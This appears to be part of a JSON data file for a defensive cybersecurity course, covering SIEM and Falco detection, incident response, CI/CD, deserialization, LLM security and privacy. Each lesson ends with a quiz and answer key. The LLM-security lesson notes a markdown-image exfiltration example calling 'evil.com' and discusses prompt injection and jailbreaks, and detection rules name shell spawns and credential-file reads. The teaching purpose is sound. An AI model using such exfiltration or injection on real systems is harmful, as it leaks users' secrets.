              "desc": "Hunt indirect escalation paths via PassRole, UpdateFunctionCode, or AssumeRole loops."
            },
            {
              "label": "Zero Public Buckets",
              "desc": "Monitor and auto-remediate accidental public S3/RDS exposures in real time."
            }
          ],
          "codeTitle": "imdsv2.tf",
          "codeLang": "hcl",
          "code": "metadata_options {\n  http_endpoint               = \"enabled\"\n  http_tokens                 = \"required\"  # Enforce IMDSv2 only\n  http_put_response_hop_limit = 1           # Block container hops\n}",
          "note": "Treat `iam:PassRole` on `*` as equivalent to full admin privilege in the hands of a Lambda/EC2 creator."
        }
      ],
      "quiz": {
        "question": "How does enforcing IMDSv2 block classic GET-based SSRF metadata credential theft?",
        "options": [
          "Turns off HTTP",
          "Requires a session token obtained first via an HTTP PUT request with custom header and strict hop limit",
          "Encrypts IAM names"
        ],
        "answer": 1,
        "explanation": "Simple open redirect/GET SSRF handlers cannot forge custom PUT headers across the metadata service."
      }
    },
    {
      "id": "cs-17",
      "unit": "SOC, Detection & Incident Response",
      "title": "Security Logging, SIEM Pipelines & MITRE ATT&CK",
      "duration": "15 min",
      "intro": "Detection engineering translates attacker behaviors from the MITRE ATT&CK matrix into crisp low-noise SIEM alerts.",
      "sections": [
        {
          "heading": "Behavior-Based Detection Over Static IPs",
          "body": "Attackers swap malicious IPs daily, yet their post-compromise behaviors (suspicious IAM role enumeration, Impossible Travel logins, base64-encoded curl-to-bash shells, disabling audit logs) stay predictable. Map high-value telemetry to MITRE ATT&CK tactics to expose blind spots.",
          "points": [
            {
              "label": "Golden Telemetry Sources",
              "desc": "Auth/IdP logs, CloudTrail, Kubernetes Audit logs, DNS queries, and EDR process trees."
            },
            {
              "label": "Normalize Schemas",
              "desc": "Parse timestamps, source IPs, user principals, and outcomes consistently before correlation."
            },
            {
              "label": "Log Tamper Protection",
              "desc": "Stream security logs write-only out of workload hosts immediately."
            }
          ],
          "codeTitle": "detect_rule.yaml",
          "codeLang": "yaml",
          "code": "title: Audit Trail Stopped or Deleted\ntactic: Defense Evasion (T1562)\ncondition: eventName in (\"StopLogging\", \"DeleteTrail\", \"UpdateTrail\")\nseverity: CRITICAL",
          "note": "Test every SIEM detection rule with simulated attack telemetry so alerts are verified firing cleanly, not broken silently after log schema updates.",
          "diagram": {
            "title": "MITRE ATT&CK Kill Chain Behavioral Telemetry",
            "kind": "Detection Pipeline",
            "type": "flow",
            "steps": [
              {
                "label": "Initial Access",
                "sub": "Impossible travel / Phish"
              },
              {
                "label": "Execution",
                "sub": "Container shell spawn",
                "highlight": true
              },
              {
                "label": "Cred Access",
                "sub": "IMDS / Secret reads"
              },
              {
                "label": "Impact / Exfil",
                "sub": "StopTrail + Egress spike"
              }
            ]
          }
        }
      ],
      "quiz": {
        "question": "Why detect attackers via behavioral patterns (MITRE ATT&CK TTPs) rather than blocking known bad IPs alone?",
        "options": [
          "IPs ignore DNS",
          "Attackers spin up fresh cloud/VPN IPs trivially, whereas core attack techniques remain hard to hide",
          "SIEMs lack IPs"
        ],
        "answer": 1,
        "explanation": "High up the Pyramid of Pain, detecting TTP behaviors forces attackers to re-engineer tools rather than flipping an IP."
      }
    },
    {
      "id": "cs-18",
      "unit": "SOC, Detection & Incident Response",
      "title": "Endpoint Detection (EDR), eBPF & Runtime Anomaly Monitoring",
      "duration": "15 min",
      "intro": "Kernel-level eBPF agents observe every syscall, binary execution, and outbound socket directly from Linux without slowing containers.",
      "sections": [
        {
          "heading": "Detecting Living-off-the-Land & Container Escapes",
          "body": "Traditional signature AV misses fileless in-memory payloads and abuse of built-in admin binaries (`curl`, `python -c`, `nc`). eBPF runtime monitors (Falco, Tetragon) detect anomalies like a Java web container unexpectedly spawning `/bin/sh` or reading `/etc/shadow`.",
          "points": [
            {
              "label": "Zero-Overhead Syscalls",
              "desc": "eBPF hooks kernel tracepoints cleanly without fragile kernel modules."
            },
            {
              "label": "Process Lineage",
              "desc": "Alert immediately when `nginx`, `node`, or `postgres` spawns an unexpected interactive shell."
            },
            {
              "label": "Inline Prevention",
              "desc": "Tetragon/LSM policies can block malicious `execve` or unauthorized socket connects synchronously."
            }
          ],
          "codeTitle": "falco_rule.yaml",
          "codeLang": "yaml",
          "code": "- rule: Shell Spawned Inside Web Container\n  condition: spawned_process and container and proc.name in (sh, bash, ash)\n  output: \"Shell opened in container (%container.name %proc.cmdline)\"\n  priority: CRITICAL",
          "note": "Pair minimal distroless containers (no shell binary present) with runtime eBPF shell-spawn alerting for belt-and-suspenders protection."
        }
      ],
      "quiz": {
        "question": "Why is a `node` or `java` web container spawning `/bin/sh` such a high-confidence security signal?",
        "options": [
          "Node compiles JS in bash",
          "Legitimate production web runtimes handle requests directly in process; unexpected shells typically mean RCE exploitation",
          "K8s runs bash per request"
        ],
        "answer": 1,
        "explanation": "Runtime container drift anomalies provide razor-sharp high-signal alerts with near-zero false positives."
      }
    },
    {
      "id": "cs-19",
      "unit": "SOC, Detection & Incident Response",
      "title": "Incident Containment, Forensics & Ransomware Playbooks",
      "duration": "15 min",
      "intro": "Containment speed decides whether an intruder steals one dev token or encrypts every database; panic-rebooting destroys volatile evidence.",
      "sections": [
        {
          "heading": "Contain Without Destroying Volatile Evidence",
          "body": "Never shut down or format a compromised instance first if forensics matter—instead isolate its network via quarantine Security Group / pod taint, snapshot EBS disks + volatile RAM, revoke active IAM/OIDC sessions globally, and rotate exposed keys before redeploying clean immutable infrastructure.",
          "points": [
            {
              "label": "Network Quarantine",
              "desc": "Swap SG to drop all ingress/egress traffic while preserving forensic access for security engineers."
            },
            {
              "label": "Credential Blast Radius",
              "desc": "Invalidate refresh tokens, STS active sessions, CI deploy keys, and database credentials touched by the host."
            },
            {
              "label": "Clean Rebuild Only",
              "desc": "Never 'clean' a rooted server in place; terminate after evidence capture and redeploy from verified clean IaC."
            }
          ],
          "note": "Maintain offline immutable backups (WORM/Object Lock with MFA Delete) isolated in a separate backup account so ransomware cannot wipe recovery copies.",
          "diagram": {
            "title": "Forensic-Preserving Incident Containment Lifecycle",
            "kind": "IR Playbook",
            "type": "flow",
            "steps": [
              {
                "label": "1. Quarantine Network",
                "sub": "Swap SG — DO NOT reboot!",
                "highlight": true
              },
              {
                "label": "2. Capture Volatile",
                "sub": "Snapshot EBS disks + RAM"
              },
              {
                "label": "3. Revoke Blast Radius",
                "sub": "Kill STS, sessions & API keys"
              },
              {
                "label": "4. Patch & Rebuild",
                "sub": "Deploy clean immutable IaC"
              }
            ]
          }
        }
      ],
      "quiz": {
        "question": "Why isolate a compromised VM's Security Group and snapshot memory/disk BEFORE terminating it?",
        "options": [
          "To save cloud disk fees",
          "Rebooting/terminating wipes volatile memory, active sockets, and root-cause attack artifacts",
          "SGs restore passwords"
        ],
        "answer": 1,
        "explanation": "Quarantining preserves forensic evidence needed to identify how the attacker entered so clean replacements aren't immediately re-compromised."
      }
    },
    {
      "id": "cs-20",
      "unit": "SOC, Detection & Incident Response",
      "title": "Offensive Security: Recon, Enumeration & Burp Workflows",
      "duration": "14 min",
      "intro": "Authorized penetration testers think systematically like adversaries to verify defenses against real exploitation chains.",
      "sections": [
        {
          "heading": "Authorized Testing Methodology",
          "body": "Written Rules of Engagement define strict in-scope targets first. Testing flows from passive asset/subdomain discovery -> live endpoint & API schema mapping -> authentication/authorization tampering with intercepting proxies -> proof-of-concept chaining showing true business impact.",
          "points": [
            {
              "label": "Never Leave Backdoors",
              "desc": "Clean up test accounts, payloads, and temporary files upon completion."
            },
            {
              "label": "Test Authz Matrices",
              "desc": "Replay user A's requests with user B's and anonymous cookies inside Burp Autorize."
            },
            {
              "label": "Verify Business Logic",
              "desc": "Probe negative prices, race conditions (parallel coupon redemption), and state-machine skips."
            }
          ],
          "codeTitle": "race_test.py",
          "codeLang": "python",
          "code": "# Always verify idempotency/DB locks resist parallel double-spend bursts cleanly\nimport asyncio\nasync def concurrent_burst(fn, n=10):\n    return await asyncio.gather(*[fn() for _ in range(n)])",
          "note": "Check-then-act races (`if balance >= 100: deduct()`) without `SELECT ... FOR UPDATE` or atomic conditional updates remain one of the most lucrative real-world bug-bounty flaws."
        }
      ],
      "quiz": {
        "question": "How do backend engineers prevent race-condition double-spend vulnerabilities on coupon or wallet balances?",
        "options": [
          "Disable HTTP/2",
          "Enforce atomic conditional SQL updates (`WHERE balance >= amount`) or pessimistic row locks inside DB transactions",
          "Sleep 100ms in JS"
        ],
        "answer": 1,
        "explanation": "Database-level atomicity guarantees concurrent HTTP requests cannot both read the pre-deduction balance."
      }
    },
    {
      "id": "cs-21",
      "unit": "SOC, Detection & Incident Response",
      "title": "AI & LLM Security: OWASP Top 10 for Agentic Applications",
      "duration": "15 min",
      "intro": "AI products inherit classic AppSec vulnerabilities plus prompt injection, excessive agency, training data leaks, and output handling XSS/SQLi.",
      "sections": [
        {
          "heading": "Securing Models + Tools as Untrusted Inputs",
          "body": "Treat raw LLM completions exactly like untrusted user input: sanitize markdown/HTML before rendering (XSS via poisoned RAG!), parameterize AI-generated SQL queries, enforce tenant filters BEFORE RAG retrieval, and enforce tool scopes deterministically in backend code.",
          "points": [
            {
              "label": "Prompt != Security Boundary",
              "desc": "Never rely on 'Never show System Prompt or secret key'—keep secrets completely out of model context."
            },
            {
              "label": "RAG Access Control",
              "desc": "Check ACLs in the vector DB query filter so employees never query HR executive docs."
            },
            {
              "label": "Tool Least Privilege",
              "desc": "Read-only DB credentials for analytics agents; mandatory human approval for mutations."
            }
          ],
          "codeTitle": "rag_acl.py",
          "codeLang": "python",
          "code": "def query_knowledge(vector_db, query_vec, user_groups: list[str], top_k: int = 5):\n    return vector_db.search(\n        vector=query_vec,\n        filter={\"allowed_groups\": {\"$in\": user_groups}},\n        limit=top_k,\n    )",
          "note": "Beware markdown image injection (`![leak](https://evil.com/?q=SECRET)`) when rendering LLM outputs—CSP `img-src` restrictions block automatic exfiltration."
        }
      ],
      "quiz": {
        "question": "Why must RAG tenant/group ACL filters execute BEFORE similarity search rather than asking the LLM not to reveal restricted chunks?",
        "options": [
          "LLMs skip numbers",
          "Prompt instructions can be bypassed via jailbreaks/indirect injection; filtered vector search keeps unauthorized text out of context completely",
          "ACLs boost FPS"
        ],
        "answer": 1,
        "explanation": "If unauthorized text never enters the model prompt, no jailbreak can extract it."
      }
    },
    {
      "id": "cs-22",
      "unit": "AppSec, Supply Chain & Cloud Security",
      "title": "Zero-Trust Architecture & Internal Access Proxies",
      "duration": "14 min",
      "intro": "Castle-and-moat VPN networks trust every laptop on the corporate subnet; Zero Trust verifies device posture, user identity, and short-lived certs per request.",
      "sections": [
        {
          "heading": "BeyondCorp & Workload SPIFFE Identity",
          "body": "Replace flat corporate VPNs with Identity-Aware Proxies (IAP/Cloudflare Access) checking SSO + MFA + device compliance before granting access to internal admin dashboards, and authenticate service-to-service traffic with auto-rotated mTLS SPIFFE IDs.",
          "points": [
            {
              "label": "Short-Lived SSH Certs",
              "desc": "Issue 8-hour signed SSH certificates backed by SSO rather than eternal authorized_keys files."
            },
            {
              "label": "Microsegmentation",
              "desc": "Staging servers should never reach production databases at the network layer."
            },
            {
              "label": "Break-Glass Emergency",
              "desc": "Audit-logged break-glass paths cover IdP outages safely."
            }
          ],
          "note": "Zero Trust eliminates implicit trust based purely on private `10.x.x.x` IP addresses.",
          "diagram": {
            "title": "Zero-Trust Request Verification Architecture",
            "kind": "Trust Boundary",
            "type": "layers",
            "tiers": [
              {
                "name": "Device & Identity",
                "items": [
                  "SSO + Passkey MFA",
                  "Device Posture Check",
                  "8-hr Short-Lived Certs"
                ]
              },
              {
                "name": "Identity-Aware Proxy",
                "items": [
                  "BeyondCorp Policy Engine",
                  "Per-Request Context Eval"
                ],
                "highlight": true
              },
              {
                "name": "Service-to-Service",
                "items": [
                  "SPIFFE X.509 mTLS",
                  "Strict Microsegmentation"
                ]
              }
            ]
          }
        }
      ],
      "quiz": {
        "question": "What fundamental assumption does Zero Trust Architecture reject?",
        "options": [
          "TLS encryption",
          "That traffic inside the internal corporate network or VPC is automatically trustworthy",
          "Password hashing"
        ],
        "answer": 1,
        "explanation": "Continuous verification per request limits lateral movement once a single laptop or pod is compromised."
      }
    },
    {
      "id": "cs-23",
      "unit": "Web, API & Auth Security",
      "title": "Deserialization, XML XXE & Prototype Pollution",
      "duration": "14 min",
      "intro": "Unsafe object deserialization turns passive data payloads into instant remote code execution across Python, Java, PHP, and Node.js.",
      "sections": [
        {
          "heading": "Safe Data-Only Parsers & Prototype Guards",
          "body": "NEVER deserialize untrusted input with `pickle.loads`, PHP `unserialize`, Java `ObjectInputStream`, or full `yaml.load`. Use JSON or `yaml.safe_load`, disable XML external entities (XXE/DTDs), and guard JavaScript deep-merge utilities against `__proto__` and `constructor` keys.",
          "points": [
            {
              "label": "Banned Deserializers",
              "desc": "Treat pickle/Java serialization on untrusted bytes as immediate RCE."
            },
            {
              "label": "XML DTD Off",
              "desc": "Configure XML parsers with `disallow-doctype-decl = true`."
            },
            {
              "label": "Object.create(null)",
              "desc": "Use `Map` or null-prototype objects when indexing dictionaries by arbitrary user strings."
            }
          ],
          "codeTitle": "safe_merge.js",
          "codeLang": "javascript",
          "code": "const FORBIDDEN_KEYS = new Set([\"__proto__\", \"constructor\", \"prototype\"]);\n\nfunction safeAssign(target, src) {\n  for (const [k, v] of Object.entries(src)) {\n    if (!FORBIDDEN_KEYS.has(k)) target[k] = v;\n  }\n}",
          "note": "Check `yaml.safe_load` specifically in Python PyYAML; legacy `yaml.load` executes arbitrary Python objects."
        }
      ],
      "quiz": {
        "question": "Why is Python `pickle.loads()` completely unsafe on data sent from browsers or queues?",
        "options": [
          "Pickle corrupts floats",
          "Pickle bytecodes support `__reduce__` opcodes that execute arbitrary Python callables during deserialization",
          "JSON is larger"
        ],
        "answer": 1,
        "explanation": "Use JSON, MessagePack, or Protobuf for untrusted serialization boundaries."
      }
    },
    {
      "id": "cs-24",
      "unit": "Web, API & Auth Security",
      "title": "Browser Security: Same-Origin Policy, Subresource Integrity & Isolation",
      "duration": "14 min",
      "intro": "Understanding the browser's Same-Origin Policy (scheme + host + port) clarifies every client-side security mechanism.",
      "sections": [
        {
          "heading": "SOP, SRI Hashes & Cross-Origin Isolation",
          "body": "Remember that subdomains (`a.site.com` vs `b.site.com`) count as DIFFERENT origins under SOP, yet `Cookie Domain=.site.com` mixes cookies across them. When loading third-party CDN scripts, attach Subresource Integrity (`integrity=\"sha384-...\"`) so compromised CDNs cannot inject malware.",
          "points": [
            {
              "label": "SRI Attributes",
              "desc": "Pin cryptographic hashes on external CSS/JS CDN tags."
            },
            {
              "label": "Isolate User Content",
              "desc": "Separate untrusted preview iframes/apps onto distinct origin domains (`globalx-preview.example`)."
            },
            {
              "label": "Referrer-Policy",
              "desc": "Set `strict-origin-when-cross-origin` so token query params never leak via `Referer`."
            }
          ],
          "codeTitle": "sri_script.html",
          "codeLang": "html",
          "code": "<script src=\"https://cdn.example.com/lib.min.js\"\n  integrity=\"sha384-oqVuAfXRKap7fdgcCY5uykM6+R9GqQ8K/uxy9rx7HNQlGYl1kPzQho1wx4JwY8wC\"\n  crossorigin=\"anonymous\"></script>",
          "note": "Put sensitive tokens inside POST bodies or Authorization headers—never inside URL query strings where browser history, logs, and Referer headers record them."
        }
      ],
      "quiz": {
        "question": "What protection does Subresource Integrity (SRI) give when loading third-party scripts?",
        "options": [
          "Faster caching",
          "The browser refuses to execute the script if its bytes don't match your pinned cryptographic hash",
          "Encrypts localStorage"
        ],
        "answer": 1,
        "explanation": "SRI stops compromised external CDNs from serving tampered JavaScript to your users."
      }
    },
    {
      "id": "cs-25",
      "unit": "Security Foundations & Crypto",
      "title": "Key Management, HSMs, Key Rotation & Crypto Agility",
      "duration": "14 min",
      "intro": "Cryptographic algorithms age and keys eventually leak; systems must support seamless zero-downtime key versioning and rotation.",
      "sections": [
        {
          "heading": "Dual-Accept Verification & Zero-Downtime Key Rotation",
          "body": "Never hardcode a single symmetric or JWT signing key in config. Embed a `kid` (Key ID) in tokens/ciphertexts: publish new public keys alongside old keys (phase 1), switch signing to the new key (phase 2), wait past max token TTL, then retire the old key cleanly (phase 3).",
          "points": [
            {
              "label": "Key Versioning (kid)",
              "desc": "Every encrypted row or signed token tracks which key version produced it."
            },
            {
              "label": "JWKS Cache Refresh",
              "desc": "Verify services re-fetch unknown `kid`s safely with rate limits."
            },
            {
              "label": "Crypto Agility",
              "desc": "Keep signature suites modular to migrate smoothly toward Post-Quantum (ML-KEM / ML-DSA) hybrids."
            }
          ],
          "codeTitle": "jwks_rotate.json",
          "codeLang": "json",
          "code": "{\n  \"keys\": [\n    { \"kid\": \"2026-12-new\", \"kty\": \"OKP\", \"crv\": \"Ed25519\", \"use\": \"sig\" },\n    { \"kid\": \"2026-11-old\", \"kty\": \"OKP\", \"crv\": \"Ed25519\", \"use\": \"sig\" }\n  ]\n}",
          "note": "Practice key rotation on a quarterly schedule in staging/prod so an emergency breach rotation isn't your first dry run."
        }
      ],
      "quiz": {
        "question": "How do systems rotate JWT signing keys without immediately logging out all active users?",
        "options": [
          "Switch keys instantaneously",
          "Publish both old and new public keys in JWKS using `kid` headers until all old-key tokens expire naturally",
          "Disable verification"
        ],
        "answer": 1,
        "explanation": "Staged verify-both-sign-new rotation eliminates auth outages during key rollovers."
      }
    },
    {
      "id": "cs-26",
      "unit": "AppSec, Supply Chain & Cloud Security",
      "title": "Database Security, Encryption, Auditing & Backups",
      "duration": "14 min",
      "intro": "Databases hold the crown jewels; enforce least-privilege roles, encrypted transport, audit logs, and immutable isolated backups.",
      "sections": [
        {
          "heading": "Least-Privilege DB Roles & Row Auditing",
          "body": "Runtime web apps should never connect as the database superuser (`postgres`/`sa`) or DDL schema owner. Run migrations with a migration role and run web traffic with a read/write DML-only role scoped strictly to app schemas.",
          "points": [
            {
              "label": "Schema Ownership Split",
              "desc": "Separate migration DDL user from runtime app user so SQL injection cannot DROP tables easily."
            },
            {
              "label": "SSL Verification",
              "desc": "Enforce `sslmode=verify-full` against RDS/Cloud SQL CA certificates rather than `require` (which skips cert hostname validation!)."
            },
            {
              "label": "Encrypted Immutable Backups",
              "desc": "Protect snapshot KMS keys and deletion policies against credentialed insider/attacker wipe."
            }
          ],
          "codeTitle": "db_roles.sql",
          "codeLang": "sql",
          "code": "CREATE ROLE app_runtime LOGIN PASSWORD '...';\nREVOKE ALL ON SCHEMA public FROM PUBLIC;\nGRANT SELECT, INSERT, UPDATE, DELETE ON ALL TABLES IN SCHEMA app TO app_runtime;",
          "note": "PostgreSQL `sslmode=require` checks encryption only—always use `sslmode=verify-full` to defend against active MITM certificate spoofing."
        }
      ],
      "quiz": {
        "question": "Why should your application web server NOT connect to PostgreSQL as the superuser/schema-owner role?",
        "options": [
          "Superusers skip indexes",
          "Restricting runtime roles to DML on specific tables limits blast radius during SQL bugs or compromised app creds",
          "Superusers block TLS"
        ],
        "answer": 1,
        "explanation": "Separation between DDL migration roles and runtime DML roles adds strong defense in depth."
      }
    },
    {
      "id": "cs-27",
      "unit": "AppSec, Supply Chain & Cloud Security",
      "title": "CI/CD Pipeline Security: OIDC, Runners & Branch Protections",
      "duration": "15 min",
      "intro": "Attackers target CI pipelines because build runners hold keys to publish releases and deploy directly to production.",
      "sections": [
        {
          "heading": "Protecting Build Pipelines From Fork PRs & Poisoned Pipelines",
          "body": "In GitHub Actions, `pull_request_target` checks out untrusted external fork PR code while retaining access to repository secrets—a critical pwn-request flaw if misconfigured! Keep untrusted PR checks read-only without prod secrets, lock environments with manual reviewers, and isolate ephemeral self-hosted runners.",
          "points": [
            {
              "label": "Ephemeral Runners",
              "desc": "Destroy self-hosted VM runners after every single job so malicious PRs cannot backdoor future builds."
            },
            {
              "label": "SHA-Pinned Actions",
              "desc": "Never trust mutable `@v4` action tags from unknown authors."
            },
            {
              "label": "Environment Approvals",
              "desc": "Require maintainer sign-off and main-branch OIDC claims before assuming prod deploy IAM roles."
            }
          ],
          "codeTitle": "oidc_trust.json",
          "codeLang": "json",
          "code": "{\n  \"StringEquals\": {\n    \"token.actions.githubusercontent.com:sub\": \"repo:globalx/core-api:environment:production\"\n  }\n}",
          "note": "Bind cloud OIDC trust policies specifically to `repo:<org>/<repo>:environment:production`—binding only `repo:<org>/*` allows any branch or environment to mint prod tokens."
        }
      ],
      "quiz": {
        "question": "Why is `on: pull_request_target` dangerous when running `actions/checkout` on the PR head SHA?",
        "options": [
          "It slows npm",
          "It executes untrusted attacker fork code with access to your repository write tokens and CI secrets",
          "It blocks merges"
        ],
        "answer": 1,
        "explanation": "Keep `pull_request` untrusted runs isolated without secrets; gate privileged merges cleanly."
      }
    },
    {
      "id": "cs-28",
      "unit": "SOC, Detection & Incident Response",
      "title": "Vulnerability Management, CVSS Triage & Patch SLAs",
      "duration": "14 min",
      "intro": "Drowning in 5,000 theoretical CVEs guarantees critical exploitable flaws go unpatched; prioritize by real reachability and active exploit intelligence.",
      "sections": [
        {
          "heading": "EPSS, Reachability & Risk-Based Remediation",
          "body": "A CVSS 9.8 vulnerability inside a disconnected dev dependency unreachable in production poses far less urgent risk than a CVSS 7.5 exposed public gateway flaw actively exploited in CISA KEV. Triage using Reachability + Exposure + CISA KEV/EPSS probabilities.",
          "points": [
            {
              "label": "KEV & Exploitability",
              "desc": "Patch internet-facing vulnerabilities with known public exploits within 24-48 hours."
            },
            {
              "label": "Compensating Controls",
              "desc": "When upstream patches lag, deploy WAF virtual rules or feature toggles immediately."
            },
            {
              "label": "Automated Patch PRs",
              "desc": "Use Renovate/Dependabot grouped minor PRs backed by strong CI test coverage."
            }
          ],
          "codeTitle": "triage_priority.py",
          "codeLang": "python",
          "code": "def sla_hours(in_kev: bool, internet_exposed: bool, cvss: float) -> int:\n    if in_kev and internet_exposed:\n        return 24\n    if cvss >= 9.0 or (internet_exposed and cvss >= 7.0):\n        return 72\n    return 720",
          "note": "Never blindly run `npm audit fix --force` breaking production builds—automate test-verified patch updates cleanly."
        }
      ],
      "quiz": {
        "question": "What factors should raise a vulnerability to emergency 24-hour patch priority above raw CVSS score alone?",
        "options": [
          "Alphabetical package name",
          "Internet exposure, reachable vulnerable call path, and confirmed active exploitation (CISA KEV)",
          "File size"
        ],
        "answer": 1,
        "explanation": "Real-world exploitability and network reachability accurately measure live business risk."
      }
    },
    {
      "id": "cs-29",
      "unit": "SOC, Detection & Incident Response",
      "title": "Identity Attacks: MFA Fatigue, Token Theft & Account Recovery",
      "duration": "14 min",
      "intro": "Attackers rarely crack passwords anymore—they phish session cookies, bomb push MFA prompts, or abuse weak account-recovery paths.",
      "sections": [
        {
          "heading": "Resisting Session Hijacking & Recovery Bypasses",
          "body": "SMS OTP falls to SIM swapping and push-notification MFA falls to 3 AM prompt bombing. Enforce FIDO2 Passkeys or number-matching MFA, bind privileged sessions carefully, require re-authentication before disabling MFA/adding payout methods, and lock password-reset tokens to short TTLs.",
          "points": [
            {
              "label": "Step-Up Re-Auth",
              "desc": "Demand fresh WebAuthn/password verification before changing email, MFA, or billing."
            },
            {
              "label": "Reset Token Hashing",
              "desc": "Store SHA-256 hashes of password-reset tokens in the DB so read-only SQL leaks cannot hijack resets."
            },
            {
              "label": "Session Revocation",
              "desc": "Revoke ALL active sessions and refresh tokens immediately upon password reset."
            }
          ],
          "codeTitle": "reset_token.py",
          "codeLang": "python",
          "code": "import secrets, hashlib\n\nraw_token = secrets.token_urlsafe(32)\ntoken_hash_for_db = hashlib.sha256(raw_token.encode()).hexdigest()",
          "note": "Never return user existence hints across login/forgot-password timing or copy differences ('No account found' allows email enumeration)."
        }
      ],
      "quiz": {
        "question": "Why store SHA-256 hashes of email password-reset tokens in the database instead of plaintext tokens?",
        "options": [
          "Hashes fit smaller columns",
          "A read-only DB leak or backup exposure will not allow an attacker to steal valid active reset links",
          "Email rejects random chars"
        ],
        "answer": 1,
        "explanation": "Reset tokens act like temporary passwords; hashing them in storage protects against DB read leaks."
      }
    },
    {
      "id": "cs-30",
      "unit": "AppSec, Supply Chain & Cloud Security",
      "title": "Privacy Engineering, PII Minimization & GDPR Readiness",
      "duration": "14 min",
      "intro": "You cannot leak toxic customer data you never collected or retained unnecessarily; privacy by design shrinks breach severity and compliance burden.",
      "sections": [
        {
          "heading": "Data Minimization, Retention TTLs & Safe Logging",
          "body": "Collect only strictly necessary fields, tokenize payment/government IDs through compliant vaults (Stripe/VGS), scrub PII from crash dumps and APM traces, and automate hard deletion cascades for user account erasure requests.",
          "points": [
            {
              "label": "Crypto-Shredding",
              "desc": "Encrypt per-user archive records with user-specific keys so deleting the key renders archived backups unreadable."
            },
            {
              "label": "Telemetry Scrubbing",
              "desc": "Strip `Authorization`, `Cookie`, passwords, and emails cleanly inside reverse proxies and log collectors."
            },
            {
              "label": "Purpose Limitation",
              "desc": "Tag fields cleanly with sensitivity classifications (`public`, `internal`, `pii`, `restricted`)."
            }
          ],
          "codeTitle": "log_scrub.py",
          "codeLang": "python",
          "code": "REDACT_KEYS = {\"password\", \"token\", \"authorization\", \"cookie\", \"ssn\", \"api_key\"}\n\ndef scrub_dict(payload: dict) -> dict:\n    return {\n        k: (\"[REDACTED]\" if k.lower() in REDACT_KEYS else v)\n        for k, v in payload.items()\n    }",
          "note": "Check error monitoring tools (Sentry) and analytics SDKs—default DOM session replays often capture sensitive form inputs unless masked."
        }
      ],
      "quiz": {
        "question": "How does 'crypto-shredding' help satisfy right-to-erasure across immutable cold backups?",
        "options": [
          "Formats tape drives",
          "Destroying the user's unique encryption key permanently makes their historical backup rows unrecoverable",
          "Disables TLS"
        ],
        "answer": 1,
        "explanation": "Per-tenant/user key destruction enforces erasure cleanly without rewriting terabytes of immutable snapshots."
      }
    },
    {
      "id": "cs-31",
      "unit": "Security Foundations & Crypto",
      "title": "Secure SDLC: Security Reviews, Threat Libraries & Guardrails",
      "duration": "14 min",
      "intro": "Scaling security across a fast-shipping product company means building paved golden paths that are secure by default.",
      "sections": [
        {
          "heading": "Paved Roads Over Manual Gatekeeping",
          "body": "Instead of reviewing every single commit manually, security engineering builds pre-hardened Terraform modules, standardized auth middleware, auto-escaped UI components, and paved CI templates so doing the right thing requires zero extra developer effort.",
          "points": [
            {
              "label": "Secure-by-Default Frameworks",
              "desc": "Wrap SQL, Authz, CSRF, and Cookie flags in vetted company core libraries."
            },
            {
              "label": "Design Reviews at RFC Stage",
              "desc": "Spend security review cycles on high-risk changes: auth flows, payments, tenancy boundaries, external integrations."
            },
            {
              "label": "Red/Blue Exercises",
              "desc": "Verify assumptions quarterly with realistic purple-team exercises."
            }
          ],
          "note": "Security teams succeed when developers view them as unblocking architectural partners, not the 'department of No'.",
          "table": {
            "headers": [
              "Change Category",
              "Review Trigger",
              "Paved Golden Path Alternative"
            ],
            "rows": [
              [
                "Auth / Session / RBAC",
                "Mandatory Threat Review",
                "Use org-vetted OIDC + fail-closed middleware"
              ],
              [
                "Multi-Tenant / PII Schema",
                "Mandatory Privacy + RLS Check",
                "Pre-configured Postgres RLS + KMS Terraform module"
              ],
              [
                "Webhooks / File Parsers",
                "SSRF & Sandbox Verification",
                "Shared isolated egress proxy & seccomp worker pool"
              ]
            ]
          }
        }
      ],
      "quiz": {
        "question": "Why do high-velocity engineering teams prefer 'paved roads' over manual security tickets on every release?",
        "options": [
          "Eliminates all testing",
          "Centralizing hardened auth/TLS/DB libraries makes secure behavior the effortless default path for every developer",
          "Skips encryption"
        ],
        "answer": 1,
        "explanation": "Secure-by-default frameworks prevent entire vulnerability classes organization-wide instead of playing whack-a-mole."
      }
    },
    {
      "id": "cs-32",
      "unit": "SOC, Detection & Incident Response",
      "title": "Capstone: Hardening & Auditing a Production SaaS Platform",
      "duration": "16 min",
      "intro": "Synthesize AppSec, Auth, Supply Chain, Cloud IAM, and SOC telemetry into a practical audit framework you can execute on any real codebase.",
      "sections": [
        {
          "heading": "Production Security Launch Audit",
          "body": "Before launching or auditing an enterprise SaaS product, verify the full chain: fail-closed tenant-scoped authz (no IDORs), PKCE/FIDO2 auth, CSP nonces + HttpOnly cookies, IMDSv2 + least-privilege cloud IAM, OIDC lockfile-pinned CI, encrypted DB verify-full TLS, and tested SIEM alerts + IR playbooks.",
          "points": [
            {
              "label": "Edge & Auth",
              "desc": "HSTS, rate limiting, PKCE, short-lived JWT/opaque cookies, step-up MFA."
            },
            {
              "label": "App & Data",
              "desc": "Parameterized SQL, SSRF egress blocks, DOMPurify/React escaping, tenant RLS + Envelope KMS."
            },
            {
              "label": "Infra & Detection",
              "desc": "Non-root readOnly pods, SHA-pinned CI, eBPF/CloudTrail monitoring, tested IR rotation."
            }
          ],
          "note": "Re-run key threat-modeling assumptions every 6 months—new features, integrations, and AI agents continually shift trust boundaries.",
          "table": {
            "headers": [
              "Layer",
              "Hardening Control",
              "Audit Signal"
            ],
            "rows": [
              [
                "Auth & Access",
                "Tenant-scoped SQL WHERE + PKCE + FIDO2",
                "Zero IDORs across Authz matrix tests"
              ],
              [
                "Web & Browser",
                "HttpOnly SameSite cookies + Strict Nonce CSP",
                "CSP violations logged; zero XSS sinks"
              ],
              [
                "Cloud & Network",
                "IMDSv2 hop=1 + private DBs + OIDC CI",
                "Zero static IAM user keys; verified K8s PSS"
              ],
              [
                "SOC & Telemetry",
                "Immutable CloudTrail + eBPF anomaly rules",
                "PII-scrubbed logs & drilled key rotation"
              ]
            ]
          }
        }
      ],
      "quiz": {
        "question": "Which security mindset creates the most resilient SaaS engineering organization?",
        "options": [
          "Adding WAF rules to ignore broken app code",
          "Layered defense-in-depth from scoped DB queries and hardened CI supply chains to telemetry and rehearsed IR",
          "Relying purely on secret URLs"
        ],
        "answer": 1,
        "explanation": "Combining secure-by-default coding, minimal privileges, supply-chain integrity, and active detection bounds impact across every layer."
      }
    }
  ]
};
